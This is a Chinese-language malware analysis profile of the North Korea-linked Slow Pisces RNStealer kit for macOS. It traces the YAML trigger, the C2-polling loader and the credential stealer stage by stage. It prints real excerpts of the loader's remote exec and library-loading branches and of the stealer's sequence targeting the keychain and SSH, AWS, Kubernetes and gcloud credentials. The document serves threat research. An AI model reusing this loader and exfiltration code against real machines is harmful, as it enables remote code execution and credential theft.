# [sample] APT_SlowPisces_RNStealerKeychain_7f9c8142（朝鲜 Slow Pisces 轻量 Python 窃密套件：YAML 触发加载与定向窃取 login.keychain-db 及云凭据）

* **攻击类型**：国家级 APT 跨平台 / macOS 定向窃密行动（YAML 反序列化初始触发载荷 + Python 多功能轮询加载器 `RN Loader` + 32 字节 XOR 加密窃密模块 `RN Stealer` 定向窃取 macOS 钥匙串、SSH/云开发凭据与浏览器敏感文件）
* **活跃时间与地区**：Objective-See 归档收录（关联 Palo Alto Networks Unit 42 披露的朝鲜 `Slow Pisces` 行动） · 针对 macOS 终端与软件/区块链开发者环境 · 归档包 `RNStealer.zip` 体积 `4,149` 字节（解压含 4 个明文脚本/说明文件：`readme.txt` `82` 字节、`RN Loader` `3,436` 字节、`RN Stealer` `7,303` 字节、`YAML Deserialization Payload` `1,004` 字节）
* **涉事软件与样本**：
  * **威胁组织与恶意家族**：朝鲜关联 `Slow Pisces` / `RNStealer`
  * **套件内部组件**：`RNStealer/readme.txt`、`RNStealer/YAML Deserialization Payload`、`RNStealer/RN Loader`、`RNStealer/RN Stealer`
  * **伪装路径与进程名**：落盘目录 `~/Public/`；写入文件名 `__init__.py`、`init`（Windows 下为 `init.dll`）、`dockerd`、`docker-init`；环境变量 `X_DATABASE_NAME`
  * **C2 接口设计（归档内服务端主机已脱敏为 `[C&C URL]` / `[Redacted C&C Server]`）**：`RN Loader` 轮询 `/club/fb/status`、上报结果 `/club/fb/result`、上报异常 `/club/fb/report`；`RN Stealer` 使用参数 `token`（Base64 编码 JSON：`type` 取值 `'R0'` 取密钥、`'R64'` 传单文件、`'R128'` 传 ZIP 归档、`'R256'` 结束标记）与硬编码伪装 `'ip': '10.10.10.10'`
  * **定向窃密目标**：`~/Library/Keychains/login.keychain-db`、家目录浅层文件（`< 16 MB`）、`~/.ssh`、`~/.aws`、`~/.kube`、`~/.config/gcloud`，以及函数 `send_chromium` 针对近 7 天内有修改的 Chromium `Default`/`Profile *` 配置目录内 `Cookies`、`History`、`Login Data`、`Bookmarks`、`Web Data`、`Network Persistent State`、`Trust Tokens`
  * **实样 SHA-256 与本地样本总库路径**：归档 SHA-256 `7f9c81421c34f1b8603e422f9ee78bcf48b1ddb91a6e702de1b759fb8e9a475d`（本地样本总库：`样本总库_All_Samples/05_APT与其他_APT_and_Other/macOS/malicious_samples/raw_archives/RNStealer_7f9c81421c34_RNStealer.zip`；Objective-See 原始归档路径：`无障碍权限诱导攻击/datasets/mac/malware/objective_see/RNStealer.zip`）

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：YAML 反序列化触发与隐藏目录加载器落地

* **行为序列与强迫交互**：
  1. 攻击者以包含 Python 代码的 `YAML Deserialization Payload`（1,004 字节）作为初始代码执行入口，适配目标开发或服务环境中存在的不安全 YAML 解析场景（兼容 Windows 与类 Unix/macOS 环境）。
  2. 载荷执行后定位用户主目录 `~` 下的 `Public` 子目录，将内嵌的 Base64 编码载荷解码写出为 `~/Public/__init__.py`。
  3. 随后根据 `os.name` 判断操作系统：在非 Windows 系统（如 macOS）中以 `start_new_session=True` 且标准输出/错误重定向至 `DEVNULL` 的方式静默派生 `python ~/Public/__init__.py` 后台进程（Windows 下则使用 `DETACHED_PROCESS | CREATE_NEW_PROCESS_GROUP | CREATE_NO_WINDOW` 标志分离运行）。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术（整个套件由无交互的后台 Python 脚本组成）。

#### 阶段 2：`RN Loader` 清理落地痕迹并轮询远程指令

* **行为序列与强迫交互**：
  1. `RN Loader`（3,436 字节）启动后第一时间尝试删除 `~/Public/__init__.py` 以清理初始脚本痕迹，同时禁用 `urllib3` HTTPS 证书校验告警（`verify=False`）。
  2. 加载器采集宿主机的 `platform.system()`、`platform.machine()` 与 `platform.version()`，通过 `while True` 死循环每 20 秒向 `[C&C URL]/club/fb/status` 发起一次 POST 轮询请求，并根据服务端返回的 JSON 字段 `ret` 分发 5 种执行模式：
     * `ret == 0`：休眠 20 秒等待；
     * `ret == 1`：将 Base64 解码后的原生动态库写入 `~/Public/init`（Windows 为 `init.dll`），置空 `X_DATABASE_NAME` 后通过 `ctypes.cdll.LoadLibrary` 直接在当前进程内存加载，并在执行完毕后立即删除落盘文件；
     * `ret == 2`：直接对服务端下发的 Base64 源码调用 `exec(srcData)` 实现无文件内存执行 Python 二阶段载荷（如 `RN Stealer`）；
     * `ret == 3`：将服务端下发的两段二进制分别写入 `~/Public/dockerd`（伪装 Docker 守护进程名）与 `~/Public/docker-init`，赋予可执行权限后以 `subprocess.Popen([path1, path2], start_new_session=True)` 运行，向 `/club/fb/result` 回传退出码并删除 `dockerd`；
     * `ret == 9`：退出循环终止驻留；若过程中抛出任何未捕获异常，则立即将错误详情上报至 `/club/fb/report`。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

#### 阶段 3：`RN Stealer` 协商 32 字节 XOR 密钥并收集主机指纹

* **行为序列与强迫交互**：
  1. `RN Stealer`（7,303 字节）启动后生成 16 字节随机值并 Base64 编码作为全局会话 Cookie `id`。
  2. 调用 `get_key()` 向 `[Redacted C&C Server]` 发送 `token={"type": "R0"}` 请求，验证并读取服务端下发的 32 字节密钥 `xor_key`。
  3. 取得密钥后调用 `base_info()`，采集主机名（`uname_info.node`）、当前用户名（`os.getlogin()`）、操作系统详细版本、`/Applications` 目录下已安装的应用程序清单以及用户主目录 `~` 下的文件与文件夹清单，序列化为 JSON 并经 32 字节循环 XOR 加密后以 `token={"type": "R64", "kid": "base"}` 上报。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

#### 阶段 4：定向窃取钥匙串、SSH/云开发凭据与浏览器敏感文件

* **行为序列与强迫交互**：
  1. 完成主机画像后，`get_info()` 依次对高价值本地凭据位置执行体积阈值过滤（单文件上限 `16 MB`）、内存 ZIP 打包与 32 字节 XOR 加密外传（ZIP 归档标记 `type="R128"`，单文件标记 `type="R64"`）：
     * `send_directory('home/all', '', home_dir)`：非递归打包用户主目录顶层文件；
     * `send_file('keychain', os.path.join(home_dir, 'Library', 'Keychains', 'login.keychain-db'))`：直接定位并读取 macOS 登录钥匙串数据库 `login.keychain-db`；
     * `send_directory('home/ssh', 'ssh', os.path.join(home_dir, '.ssh'), True)`：递归打包全部 SSH 私钥与配置；
     * `send_directory('home/aws', 'aws', os.path.join(home_dir, '.aws'), True)`：递归打包 AWS 云凭据；
     * `send_directory('home/kube', 'kube', os.path.join(home_dir, '.kube'), True)`：递归打包 Kubernetes 集群配置与凭据；
     * `send_directory('home/gcloud', 'gcloud', os.path.join(home_dir, '.config', 'gcloud'), True)`：递归打包 Google Cloud SDK 凭据。
  2. 此外，脚本源码中还定义了 `send_chromium(bname, dir_path)` 函数，用于遍历指定浏览器配置目录下过去 **7 天内**有过修改的 `Default` 或 `Profile *` 子目录，筛选并打包外传 `Cookies`、`History`、`Login Data`、`Bookmarks`、`Web Data`、`Network Persistent State` 与 `Trust Tokens`（在当前归档版本源码的 `get_info()` 主调用序列中尚未直接启用该函数）。
  3. 全部数据上传完成后，调用 `finalize()` 发送 `token={"type": "R256"}` 通知服务端收尾。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

---

### 真实样本静态逆向与代码对抗特征

1. **`RNStealer/RN Loader` 分阶段载荷分发与内存/Docker 伪装核心代码（提取自本地归档 `RNStealer.zip`）**：
   ```python
   if res['ret'] == 1:
       if platform.system() == "Windows":
           body_path = os.path.join(directory, "init.dll")
       else:
           body_path = os.path.join(directory, "init")
       with open(body_path, "wb") as f:
           binData = base64.b64decode(res["content"])
           f.write(binData)
       os.environ["X_DATABASE_NAME"] = ""
       ctypes.cdll.LoadLibrary(body_path)
   elif res['ret'] == 2:
       srcData = base64.b64decode(res["content"])
       exec(srcData)
   elif res['ret'] == 3:
       path1 = os.path.join(directory, "dockerd")
       with open(path1, "wb") as f:
           f.write(base64.b64decode(res["content"]))
       path2 = os.path.join(directory, "docker-init")
       with open(path2, "wb") as f:
           f.write(base64.b64decode(res["param"]))
       ...
       process = subprocess.Popen([path1, path2], start_new_session=True)
   ```
2. **`RNStealer/RN Stealer` 钥匙串与开发/云凭据定向窃取序列（提取自本地归档 `RNStealer.zip`）**：
   ```python
   def get_info():
       global id
       id = base64.b64encode(os.urandom(16)).decode('utf-8')
       while True:
           if not get_key():
               break
           base_info()
           send_directory('home/all', '', home_dir)
           send_file('keychain', os.path.join(home_dir, 'Library', 'Keychains', 'login.keychain-db'))
           send_directory('home/ssh', 'ssh', os.path.join(home_dir, '.ssh'), True)
           send_directory('home/aws', 'aws', os.path.join(home_dir, '.aws'), True)
           send_directory('home/kube', 'kube', os.path.join(home_dir, '.kube'), True)
           send_directory('home/gcloud', 'gcloud', os.path.join(home_dir, '.config', 'gcloud'), True)
           finalize()
           break
   ```
3. **跨平台与隐蔽特征**：
   * 全套件仅 `4,149` 字节 ZIP 压缩包、零原生 Mach-O 二进制，完全依赖 Python 标准库与 `requests`、`urllib3` 完成载荷拉取、内存 ZIP 打包、32 字节循环 XOR 加密与 HTTPS 外传。
   * 仅在落盘后随即清理（`__init__.py`、`init`、`dockerd`），并在 `ret == 2` 分支支持无文件 `exec(srcData)`，降低磁盘静态驻留窗口。

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * [Slow Pisces: New Custom Malware Targeting Software Developers - Palo Alto Networks Unit 42](https://unit42.paloaltonetworks.com/slow-pisces-new-custom-malware/)（引用自归档内 `RNStealer/readme.txt` 原文；关联事件综述：[朝鲜 Lazarus 与 Slow Pisces 跨代 macOS 行动](./%5BAPT%5D%20%E6%9C%9D%E9%B2%9CLazarus%E4%B8%8ESlow%20Pisces%E8%B7%A8%E4%BB%A3macOS%E8%A1%8C%E5%8A%A8%EF%BC%88Dacls%E3%80%81WatchCat%E3%80%81GMERA%E3%80%81BotKing%E4%B8%8ERNStealer%EF%BC%89.md)）
* **真实下载样本**（来源池：Objective-See）：
  * `RNStealer`（`RNStealer.zip`）| SHA-256: `7f9c81421c34f1b8603e422f9ee78bcf48b1ddb91a6e702de1b759fb8e9a475d` | 本地样本总库：`样本总库_All_Samples/05_APT与其他_APT_and_Other/macOS/malicious_samples/raw_archives/RNStealer_7f9c81421c34_RNStealer.zip`
